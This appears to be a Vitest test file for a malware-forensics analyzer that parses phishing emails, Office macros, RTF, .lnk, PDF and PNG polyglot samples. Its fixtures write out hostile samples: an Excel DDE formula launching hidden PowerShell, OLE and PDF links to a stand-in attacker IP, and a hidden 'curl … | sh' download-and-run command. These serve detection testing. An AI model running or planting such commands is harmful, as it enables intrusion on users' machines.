import { describe, expect, it } from 'vitest';
import { strToU8, zipSync, zlibSync } from 'fflate';
import {
  analyzeBinaryOrFile,
  createDemoMaliciousLnk,
  createDemoOfficeDocm,
  createDemoPhishingEml,
} from '../artifactAnalyzer';

describe('Deep Email (.eml) Forensic Parser', () => {
  it('decodes RFC2047 subject, detects SPF/DKIM/DMARC fail, spoofing, link mismatch & extracts recursive attachment', () => {
    const sample = createDemoPhishingEml();
    const res = analyzeBinaryOrFile(sample.name, sample.bytes, 'file');

    expect(res.format).toBe('EML');
    expect(res.email).toBeDefined();
    expect(res.email?.headers.subject).toContain('2026');
    expect(res.email?.headers.spf).toBe('FAIL');
    expect(res.email?.headers.dkim).toBe('FAIL');
    expect(res.email?.headers.dmarc).toBe('FAIL');
    expect(res.email?.headers.spoofingWarnings.length).toBeGreaterThanOrEqual(3);
    expect(res.email?.headers.hops[0].ip).toBe('198.51.100.23');
    expect(res.email?.links.some((l) => l.mismatch)).toBe(true);
    expect(res.email?.htmlThreats.length).toBeGreaterThan(0);

    // Verify attachment extraction & recursive re-analysis
    expect(res.email?.attachments.length).toBe(1);
    const att = res.email!.attachments[0];
    expect(att.name).toBe('2026_Salary_Detail.pdf.ps1');
    expect(att.suspicious).toContain('双重扩展名');

    const recursiveRes = analyzeBinaryOrFile(att.name, att.bytes, 'file');
    expect(recursiveRes.format).toBe('Script');
    expect(recursiveRes.scriptLanguage).toBe('PowerShell');
    expect(recursiveRes.iocs.publicIps).toContain('198.51.100.23');
  });
});

describe('Deep Office (Word / Excel / PowerPoint / RTF) Parsers', () => {
  it('parses Word .docm metadata, VBA macros, AutoOpen triggers & remote template injection', () => {
    const sample = createDemoOfficeDocm();
    const res = analyzeBinaryOrFile(sample.name, sample.bytes, 'file');

    expect(res.format).toBe('Office');
    expect(res.office?.suite).toBe('Word');
    expect(res.office?.metadata['作者 (Creator)']).toBe('atk_builder');
    expect(res.office?.hasMacros).toBe(true);
    expect(res.office?.macroIndicators.length).toBeGreaterThanOrEqual(2);
    expect(res.office?.externalRelations.some((r) => r.risky && r.target.includes('evil.dotm'))).toBe(true);
    expect(res.office?.textPreview).toContain('启用内容');
    expect(res.verdict).toBe('malicious');
  });

  it('detects Excel veryHidden sheets & DDE/command formula injection', () => {
    const xlsxBytes = zipSync({
      '[Content_Types].xml': strToU8('<Types/>'),
      'xl/workbook.xml': strToU8(
        `<workbook><sheets><sheet name="Summary" sheetId="1"/><sheet name="MacroPayload" sheetId="2" state="veryHidden"/></sheets></workbook>`,
      ),
      'xl/worksheets/sheet1.xml': strToU8(
        `<worksheet><sheetData><row><c><f>=CMD|' /C powershell -w hidden -c whoami'!A0</f></c></row></sheetData></worksheet>`,
      ),
      'xl/sharedStrings.xml': strToU8(`<sst><si><t>Quarterly Financial Report</t></si></sst>`),
    });

    const res = analyzeBinaryOrFile('Q4_Finance.xlsx', xlsxBytes, 'file');
    expect(res.format).toBe('Office');
    expect(res.office?.suite).toBe('Excel');
    expect(res.office?.hiddenSheets).toEqual([{ name: 'MacroPayload', state: 'veryHidden' }]);
    expect(res.office?.formulaThreats.length).toBeGreaterThan(0);
    expect(res.findings.some((f) => f.id === 'excel_hidden_sheet')).toBe(true);
    expect(res.findings.some((f) => f.id === 'excel_dde_formula')).toBe(true);
  });

  it('extracts PowerPoint slide text & external relationships', () => {
    const pptxBytes = zipSync({
      '[Content_Types].xml': strToU8('<Types/>'),
      'ppt/slides/slide1.xml': strToU8(`<p:sld><a:t>Executive Security Briefing 2026</a:t></p:sld>`),
      'ppt/slides/_rels/slide1.xml.rels': strToU8(
        `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="http://198.51.100.23/payload.hta" TargetMode="External"/></Relationships>`,
      ),
    });

    const res = analyzeBinaryOrFile('deck.pptx', pptxBytes, 'file');
    expect(res.format).toBe('Office');
    expect(res.office?.suite).toBe('PowerPoint');
    expect(res.office?.textPreview).toContain('Executive Security Briefing 2026');
    expect(res.office?.externalRelations.some((r) => r.risky)).toBe(true);
  });

  it('detects RTF Equation.3 (CVE-2017-11882) exploit inside \\objdata', () => {
    const rtf = strToU8(
      `{\\rtf1\\ansi{\\object\\objemb{\\*\\objdata 01050000020000000b0000004571756174696f6e2e330002ce020000000000c000000000000046}}}`,
    );
    const res = analyzeBinaryOrFile('contract.rtf', rtf, 'file');
    expect(res.format).toBe('RTF');
    expect(res.findings.some((f) => f.id === 'rtf_cve_11882' && f.severity === 'critical')).toBe(true);
  });
});

describe('Deep Windows .lnk, PDF FlateDecode & PNG Polyglot Parsers', () => {
  it('parses Windows .lnk target, stealth window, attacker MachineID & auto-decodes -EncodedCommand args', () => {
    const sample = createDemoMaliciousLnk();
    const res = analyzeBinaryOrFile(sample.name, sample.bytes, 'file');

    expect(res.format).toBe('LNK');
    expect(res.lnk?.targetPath).toContain('powershell.exe');
    expect(res.lnk?.showCommand).toContain('SW_SHOWMINNOACTIVE');
    expect(res.lnk?.machineId).toBe('DESKTOP-ATK01');
    expect(res.deobfuscation.layers.length).toBeGreaterThanOrEqual(1);
    expect(res.deobfuscation.finalText).toContain('http://198.51.100.23:8080/lnk_stage.ps1');
    expect(res.verdict).toBe('malicious');
  });

  it('decompresses PDF FlateDecode streams and extracts metadata, URIs & active tags', () => {
    const hiddenJs = strToU8('eval(unescape("http://198.51.100.23/pdf_exploit")); app.alert(1);');
    const compressed = zlibSync(hiddenJs);
    const head = strToU8(
      '%PDF-1.7\n1 0 obj << /Author (EvilAuthor) /Type /Page /OpenAction << /S /JavaScript /URI (http://198.51.100.23/click) >> >> endobj\n2 0 obj << /Filter /FlateDecode >> stream\n',
    );
    const tail = strToU8('\nendstream\nendobj\n%%EOF');
    const pdf = new Uint8Array(head.length + compressed.length + tail.length);
    pdf.set(head, 0);
    pdf.set(compressed, head.length);
    pdf.set(tail, head.length + compressed.length);

    const res = analyzeBinaryOrFile('deep_phish.pdf', pdf, 'file');
    expect(res.format).toBe('PDF');
    expect(res.pdf?.version).toBe('1.7');
    expect(res.pdf?.metadata.Author).toBe('EvilAuthor');
    expect(res.pdf?.uris).toContain('http://198.51.100.23/click');
    expect(res.pdf?.decompressedStreamHits.length).toBe(1);
    expect(res.findings.some((f) => f.id === 'pdf_flate_hits')).toBe(true);
  });

  it('detects PNG polyglot trailing ZIP payload hidden after IEND chunk', () => {
    // Minimal PNG header + IEND chunk + 4-byte CRC + appended ZIP archive
    const pngStub = new Uint8Array([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4e, 0x44, 0xae, 0x42, 0x60, 0x82,
    ]);
    const hiddenZip = zipSync({ 'drop.sh': strToU8('curl http://198.51.100.23/x.sh | sh') });
    const polyglot = new Uint8Array(pngStub.length + hiddenZip.length);
    polyglot.set(pngStub, 0);
    polyglot.set(hiddenZip, pngStub.length);

    const res = analyzeBinaryOrFile('avatar_polyglot.png', polyglot, 'file');
    expect(res.format).toBe('Image');
    expect(res.imagePolyglot?.imageType).toBe('PNG');
    expect(res.imagePolyglot?.trailingSize).toBe(hiddenZip.length);
    expect(res.imagePolyglot?.hint).toContain('ZIP');
    expect(res.findings.some((f) => f.id === 'img_polyglot')).toBe(true);
  });
});
